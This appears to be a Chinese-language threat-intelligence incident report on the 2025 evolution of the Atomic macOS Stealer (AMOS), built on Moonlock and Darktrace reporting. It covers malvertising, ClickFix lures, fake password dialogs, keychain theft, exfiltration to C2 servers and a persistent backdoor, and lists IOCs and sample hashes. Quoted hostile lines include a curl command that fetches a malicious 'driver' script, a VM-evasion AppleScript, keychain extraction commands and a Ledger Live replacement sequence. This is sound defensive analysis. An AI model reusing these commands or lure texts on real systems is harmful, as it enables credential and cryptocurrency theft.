# [事件] Atomic macOS Stealer AMOS 2025演进新增持久化后门与ClickFix分发

* **攻击类型**：macOS 信息窃密器（Infostealer）向持久化远程控制后门演进（恶意搜索广告 Malvertising / 盗版破解包 / ClickFix 终端粘贴诱骗绕过 Gatekeeper + TCC 权限诱导 + `osascript` 假系统密码框索密 + `installBot` 持久化后门与 `out.zip` 外传）
* **活跃时间与地区**：2023 年起在 Telegram 以 MaaS 模式传播（月租 $1,000–$3,000 美元）；2025 年 6 月起活动显著攀升（Darktrace 于 6–10 月在全球 **24 个国家** 捕获活动，初期集中于 EMEA，随后扩展至美洲 AMS 与亚太 APAC，其中**教育行业**在 9–10 月开学季受影响最严重；2025 年 7 月、8 月、10 月在多客户环境记录连续 C2 信标与外传事件）；2025 年 8 月达峰值，CleanMyMac 用户检出量单月飙升 **300%**（数万例感染），最新变种波及全球 **120 多个国家**；2025 年 10 月 AMOS 主干 Telegram 频道、地下论坛广告及 C2 基础设施突然下线，但衍生及替代窃密变种（如 `SHAMOS`）仍在野活跃 · Moonlock 2025 年宏观统计另显示 66% 的 Mac 用户当年遭遇至少一次网络威胁，macOS 后门变种同比增长 67%，窃密变种同比增长 17%。
* **涉事软件与样本**：
  * **伪装应用与钓鱼载体**：假冒 `Homebrew`（Google 广告 `Home - Brew macOS`）、`Trading View`、`Ledger Live`、`Trezor Suite`、`Zoom`、`Photoshop`、盗版破解站（如 `haxmac[.]cc`）、假招聘视频面试平台（`digitptalent[.]com`）及假 `Cloudflare` ClickFix 人机验证页
  * **恶意家族**：`Atomic macOS Stealer`（`AMOS` / `AtomicStealer`），关联/衍生变种 `SHAMOS`、`Realst Stealer`（macOS 版内嵌 AMOS 二进制）
  * **C2 与投递基础设施**：C2 IP 段 `45.94.47.0/24`（实测端点 `45.94.47[.]158`、`45.94.47[.]149`、`45.94.47[.]211`、`45.94.47[.]144`，ASN 涉及 `AS60781 LeaseWeb Netherlands B.V.` 与 `AS57043 Hostkey B.V.`）；假驱动脚本投递地址 `https://api.web-cam.cloud/ffmpeg-ka.s`；C2 通信 URI `GET /api/tasks/[base64string]`、`POST /contact`；特征 User-Agent `curl/8.7.1`、`curl/8.7.2`；窃密压缩归档 `out.zip`
  * **高危权限与系统机制**：绕过 Gatekeeper 与 Apple 公证检查、TCC 权限诱导（`Full Disk Access`、`Screen Recording`、`Accessibility`）、`osascript` 假系统密码弹窗、`dscl . -authonly` 本地验密、`security find-generic-password` 钥匙串提取、`installBot` 持久化后门
  * **关联本地下载实样（共 4 个）**：
    * `AMOS_ComAppleHelper_78642c46`：SHA-256 `78642c461ed5447adfd63df670e79e90c2e66c0c54023cdd0056488b0909af9d`（样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AMOS_78642c461ed5_78642c461ed5447adfd63df670e79e90c2e66c0c54023cdd0056488b0909af9d.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AMOS_78642c461ed5447a.macho`）
    * `AMOS_CoreImageAgent_3a1ef9d0`：SHA-256 `3a1ef9d0cc9efbec67f9c9d31318bc7208b0ce98c2ae067896587e9ae3d504eb`（样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AMOS_3a1ef9d0cc9e_3a1ef9d0cc9efbec67f9c9d31318bc7208b0ce98c2ae067896587e9ae3d504eb.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AMOS_3a1ef9d0cc9efbec.macho`）
    * `AMOS_RandomizedAppleScript_397ee604`：SHA-256 `397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273`（样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AMOS_397ee604eb5e_397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AMOS_397ee604eb5e2090.scpt`）
    * `AMOS_TradingViewSysPrefDialog_ce3c57e6`：SHA-256 `ce3c57e6c025911a916a61a716ff32f2699f3e3a84eb0ebbe892a5d4b8fb9c7a`（样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AtomicStealer_ce3c57e6c025_AtomicStealer.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AtomicStealer_ce3c57e6c025911a.bin`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：恶意搜索广告、盗版软件与 ClickFix 剪贴板终端引流

* **行为序列与强迫交互**：
  1. **恶意搜索广告（Malvertising）**：攻击者购买 Google、Facebook 等搜索/社交平台赞助广告，针对搜索 `"install brew"`、`"download Zoom"`、`"Ledger Live Mac"` 或 `"Photoshop trial"` 的用户置顶展示高仿广告（如在 `"install brew"` 搜索结果中置顶冒用 `github.com` 与 `"Home - Brew macOS"` 标题的赞助广告，并带有 `"✓ Business identity verified"` 标识），引导进入像素级克隆的官网下载页；克隆页同时分发正常可用软件与隐藏其中的 AMOS 载荷，令受害者在软件正常运行期间毫无察觉。
  2. **ClickFix / ClickFake 终端粘贴诱骗**：受害者从搜索结果或钓鱼页面进入高仿 Cloudflare 人机验证页，页面内置教学视频、倒计时器与虚假“已验证人数”计数器制造心理紧迫感；后台 JavaScript 自动将恶意安装命令写入系统剪贴板，页面分步引导受害者按下 `Cmd + Space` 打开 `Terminal` 并按 `Cmd + V` 回车执行（据 Moonlock 引用微软 2025 数字防御报告，ClickFix 已占初始访问方式的 47%）。
  3. **盗版破解与假面试驱动诱骗**：在 Reddit 社区、BT 站或 Telegram 频道投放捆绑了窃密器的破解版 Photoshop/Final Cut Pro/Logic Pro（以及活跃盗版站 `haxmac[.]cc`），或通过 LinkedIn/Telegram/Discord 冒充招聘方引导进入在线面试平台（如 `digitptalent[.]com`），以“摄像头/麦克风被阻止、macOS 摄像头驱动存在缓存竞争条件”为由诱使执行 `curl` 驱动更新脚本 `https://api.web-cam.cloud/ffmpeg-ka.s`。
* **真实诱骗原话 / 界面文案**：

> **【Google 恶意搜索广告原话（Moonlock 报告实景截图）】**
> * `"Sponsored · github.com · Home - Brew macOS · Brew explains what it will do and then pauses before it does it. Documentation for the missing package manager for macOS. · ✓ Business identity verified"`（赞助广告 · github.com · Home - Brew macOS · Brew 会解释即将执行的操作并在执行前暂停。缺失的 macOS 包管理器文档。· ✓ 商业身份已验证）
>
> **【ClickFix 假人机验证页原话】**
> * `"1,237 users verified in the last hour"`（过去一小时已有 1,237 名用户完成验证）
> * `"To verify, please: 1. Press Cmd + Space  2. Type "Terminal" and press Enter  3. Press Cmd + V and press Enter"`（请按以下步骤验证：1. 按 Cmd + Space 2. 输入 "Terminal" 并按回车 3. 按 Cmd + V 并按回车）
>
> **【假面试平台驱动更新诱骗原话】**
> * `"Access to your camera or microphone is currently blocked."`（您的摄像头或麦克风访问当前被阻止。）
> * `"camera drive discoverer on macOS"` 存在 `"race condition in its cache usage"`（声称 macOS 摄像头驱动发现器存在缓存使用竞争条件），要求终端执行 `"update ffmpeg drivers on MacOS"`：`curl -k -o /var/tmp/ffmpeg.sh https://api.web-cam.cloud/ffmpeg-ka.s`

![阶段 1 实景（报告原图）：Moonlock 披露搜索“install brew”时置顶的恶意 Google 赞助广告“Home - Brew macOS”](../../../../assets/report_screenshots/p2_cred/moonlock-com-d99962a7b2_0a5bb1d6.png)

#### 阶段 2：绕过 Gatekeeper 拦截与假错误弹窗诱导 TCC 授信

* **行为序列与强迫交互**：
  1. 若通过 ClickFix 方式引流，由于受害者亲自在 `Terminal` 中粘贴并运行了恶意命令，脚本/二进制直接绕过浏览器下载隔离与 Gatekeeper 拦截以当前用户权限执行；若通过克隆站或破解 DMG 投递，部分安装包则通过引导用户右键覆盖未公证警告或伪装正常应用启动运行。
  2. 为突破 macOS 隐私保护核心层 TCC（Transparency, Consent, and Control），攻击者弹出伪造的安装报错对话框，将**完全磁盘访问权限（Full Disk Access）**、**屏幕录制（Screen Recording）**和**辅助功能（Accessibility）**包装成“完成安装所必需的缺失权限”，诱导受害者在后续弹出的系统授权框中逐一点击 `"Allow"`。
  3. 在加载后续载荷前，部分 AMOS 样本通过 `osascript` 调用 `system_profiler SPMemoryDataType` 检测内存信息中是否包含 `"QEMU"` 或 `"VMware"`，若命中研究虚拟机或沙箱环境则直接返回退出码 `42` 中止运行。
* **真实诱骗原话 / 界面文案**：

> **【假安装权限缺失报错弹窗原话（Moonlock 报告）】**
> * `"Installation Error: Required Permissions Missing\n\nTo complete installation, please grant the following permissions when prompted:\n✓ Full Disk Access\n✓ Screen Recording\n✓ Accessibility\n\nClick 'Allow' on all permission dialogs to continue."`（安装错误：缺少必需权限。要完成安装，请在提示时授予以下权限：✓ 完全磁盘访问权限 ✓ 屏幕录制 ✓ 辅助功能。点击所有权限对话框上的“允许”以继续。）

#### 阶段 3：高仿系统设置/应用助手密码框索密与硬件钱包助记词诱骗

* **行为序列与强迫交互**：
  1. 载荷落地后，AMOS 通过内置原生 AppKit 或调用 `osascript` 弹出高仿系统设置（`System Preferences`）或系统应用助手（`Required Application Helper`）的模态密码输入框，谎称系统需要访问设置或安装辅助组件，要求受害者输入 macOS 开机登录密码。
  2. 本地实样 `AMOS_TradingViewSysPrefDialog_ce3c57e6` 与 `AMOS_RandomizedAppleScript_397ee604` 静态逆向证实，木马在接收用户输入密码后会立即调用 `dscl . authonly` / `dscl /Local/Default -authonly` 进行本地账户密码活体验证；若输入错误或留空，则继续弹出提示框迫使用户交出正确密码。
  3. 针对加密货币用户，恶意克隆版 `Ledger Live`（如 `AMOS_RandomizedAppleScript_397ee604` 实样直接下载并替换 `/Applications` 下的正版应用）与 `Trezor Suite` 会展示高度逼真的安全警报或“严重错误”界面，诱骗用户输入 24 位钱包助记词（seed phrase）。
* **真实诱骗原话 / 界面文案**：

> **【关联实样 `AMOS_RandomizedAppleScript_397ee604` 假密码框原话前缀（静态字节实测）】**
> * `"Required Application Helper[.] Please enter device pas..."`（需要应用程序助手。请输入设备密码……）
>
> **【关联实样 `AMOS_TradingViewSysPrefDialog_ce3c57e6` 假密码框原话前缀（静态字节实测）】**
> * `"macOS needs to access System settings %s"`（macOS 需要访问系统设置……）
>
> **【假硬件钱包助记词诱骗原话（Moonlock 报告）】**
> * 克隆版 `Ledger Live` / `Trezor Suite` 展示伪造的 `"critical error"`（严重错误）及可疑活动警报，要求用户填写 24 词恢复助记词（24-word recovery phrases）。

#### 阶段 4：全量窃密打包外传（`out.zip`）与 `installBot` 持久化后门控守

* **行为序列与强迫交互**：
  1. 获取登录密码与本地权限后，AMOS 批量采集系统钥匙串（`login.keychain-db`，并通过 `security 2>&1 > /dev/null find-generic-password -ga 'Chrome'` 提取浏览器保存凭据）、Chrome/Safari/Firefox 配置文件与 Cookie、SSH 密钥、云凭据及各类加密货币钱包数据（Darktrace PCAP 捕获到 Electrum 钱包数据及密码，本地实样命中 MetaMask、CardWallet、TronWallet、Binance Chain Wallet、Math Wallet、Coinbase Wallet、Ronin Wallet）。
  2. 窃取数据被统一打包为压缩文件 `out.zip`，通过 `curl`（User-Agent `curl/8.7.1` 或 `curl/8.7.2`）向 `45.94.47.0/24` 网段 C2 IP（如 `45.94.47[.]144`、`45.94.47[.]211`）的 `/contact` URI 发起 HTTP POST 请求外传。
  3. **2025 年核心演进（持久化后门）**：新版 AMOS 在名为 `installBot` 的函数中植入持久化后门逻辑并支持 REST 风格远程任务调度。受感染 Mac 会持续通过端口 80 向 C2（如 `45.94.47[.]158`、`45.94.47[.]149`）的 `/api/tasks/[base64string]` 发起 HTTP GET 信标轮询（Darktrace 于 2025 年 7 月、8 月及 10 月在多个客户环境观测到持续数天的信标活动，且 10 月案例显示从 `45.94.47[.]149` 轮询数日后切换向 `45.94.47[.]211` POST 上传数据），使曾经一次性失窃数据的设备彻底转化为攻击者控制网络中的长期受控节点。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的界面文案（全流程在后台静默完成）。

---

### 真实样本静态逆向与代码对抗特征

1. **沙箱/虚拟机规避代码片段（Moonlock 报告披露 Atomic Stealer 实测脚本）**：
   ```applescript
   "osascript -e 'set memData to do shell script \"system_profiler SPMemoryDataType\"\nif memData contains \"QEMU\" or memData contains \"VMware\" then\n\tdo shell script \"exit 42\"\nelse\n\tdo shell script \"exit 0\"\nend if'"
   ```
2. **Darktrace 网络流量与 C2 信标特征（2025 年 6–10 月实网捕获）**：
   * 任务轮询请求：`GET /api/tasks/[base64string]`（端口 80，`User-Agent: curl/8.7.1` 或 `curl/8.7.2`，部分时段服务端返回 `503 Service Unavailable`）
   * 窃密外传请求：`POST /contact`（请求体携带包含钱包与口令信息的 `out.zip`，目标 IP 包括 `45.94.47[.]144`、`45.94.47[.]211`）
3. **关联本地 4 个实样静态字节级取证特征**：
   * **`AMOS_ComAppleHelper_78642c46`（SHA-256 `78642c461ed5447adfd63df670e79e90c2e66c0c54023cdd0056488b0909af9d`）**：`6,825,904` 字节 `Mach-O Universal Fat`（magic `cafebabe00000002`，含 `x86_64` 与 `arm64` 双架构切片），采用 UPX 加壳（`UPX_PACKED`）导致内部符号与行为字符串不可直读；其 `code_sig.signing_id` 伪造苹果系统命名空间 `com.apple.helper`（`adhoc=true`，无开发者证书），仅链接 `CoreServices` 框架。
   * **`AMOS_CoreImageAgent_3a1ef9d0`（SHA-256 `3a1ef9d0cc9efbec67f9c9d31318bc7208b0ce98c2ae067896587e9ae3d504eb`）**：`6,710,672` 字节 `Mach-O Universal Fat`（`x86_64` + `arm64`，`ncmds=17`），`code_sig.signing_id` 伪装为 `CoreImageAgent-1.4.137`（`adhoc=true`），内部无常规框架与 ObjC 方法暴露，可打印字符率 `printable_ratio` 仅 `0.001`（共 `16,281` 条随机 Base64 样密文串）以规避静态明文特征扫描。
   * **`AMOS_RandomizedAppleScript_397ee604`（SHA-256 `397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273`）**：`37,122` 字节编译型 AppleScript（magic `osas`），函数与参数名被替换为 1 位类型前缀（`f`/`v`/`p`）+ 19 位数字的 20 字符随机标识符（如 `f6683471307722975187(p7538807408459727334)`），运行时以 `& return &` 拼接后经 `osascript -e 'run script ...'` 解释执行；字节明文包含假密码弹窗串 `display dialog "Required Application Helper[.] Please enter device pas..."`、`dscl . authonly`、`security 2>&1 > /dev/null find-generic-password -ga 'Chrome'`，以及通过 `curl` 下载 `/otherassets/ledger[.]zip`、`pkill 'Ledger Live'` 并 `unzip /tmp/ledger[.]zip -d /Applications` 替换正版硬件钱包客户端的命令序列。
   * **`AMOS_TradingViewSysPrefDialog_ce3c57e6`（SHA-256 `ce3c57e6c025911a916a61a716ff32f2699f3e3a84eb0ebbe892a5d4b8fb9c7a`）**：`790,688` 字节 `Mach-O Universal Fat`（magic `cafebabe00000002`，归档内路径 `AtomicStealer/Trading View`），符号表含 `_OBJC_CLASS_$_NSTask`、`__Z8keychainv`、`__Z10systeminfov` 与 `std::__1::__fs::filesystem::recursive_directory_iterator`；明文串包含 `osascript` 调用、`macOS needs to access System settings %s`、`dscl /Local/Default -authonly`、`/Library/Keychains/login[.]keychain-db`、`security ... find-generic-password -ga 'Chrome'` 及 Firefox `Profiles` 与 7 款加密钱包路径（MetaMask、CardWallet、TronWallet、Binance Chain Wallet、Math Wallet、Coinbase Wallet、Ronin Wallet）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Moonlock: 2025 macOS Threat Report](https://moonlock.com/2025-macos-threat-report)
  * [Darktrace: Atomic Stealer Investigation](https://www.darktrace.com/blog/atomic-stealer-darktraces-investigation-of-a-growing-macos-threat)
* **真实下载样本**：
  * AMOS_ComAppleHelper（SHA-256：`78642c461ed5447adfd63df670e79e90c2e66c0c54023cdd0056488b0909af9d`，来源池：`live_malwarebazaar`） — 本地样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AMOS_78642c461ed5_78642c461ed5447adfd63df670e79e90c2e66c0c54023cdd0056488b0909af9d.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AMOS_78642c461ed5447a.macho`
  * AMOS_CoreImageAgent（SHA-256：`3a1ef9d0cc9efbec67f9c9d31318bc7208b0ce98c2ae067896587e9ae3d504eb`） — 本地样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AMOS_3a1ef9d0cc9e_3a1ef9d0cc9efbec67f9c9d31318bc7208b0ce98c2ae067896587e9ae3d504eb.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AMOS_3a1ef9d0cc9efbec.macho`
  * AMOS_RandomizedAppleScript（SHA-256：`397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273`，来源池：`live_malwarebazaar`） — 本地样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AMOS_397ee604eb5e_397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AMOS_397ee604eb5e2090.scpt`
  * AMOS_TradingViewSysPrefDialog（SHA-256：`ce3c57e6c025911a916a61a716ff32f2699f3e3a84eb0ebbe892a5d4b8fb9c7a`，来源池：`ObjectiveSee_Local` / `live_malwarebazaar`） — 本地样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AtomicStealer_ce3c57e6c025_AtomicStealer.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AtomicStealer_ce3c57e6c025911a.bin`
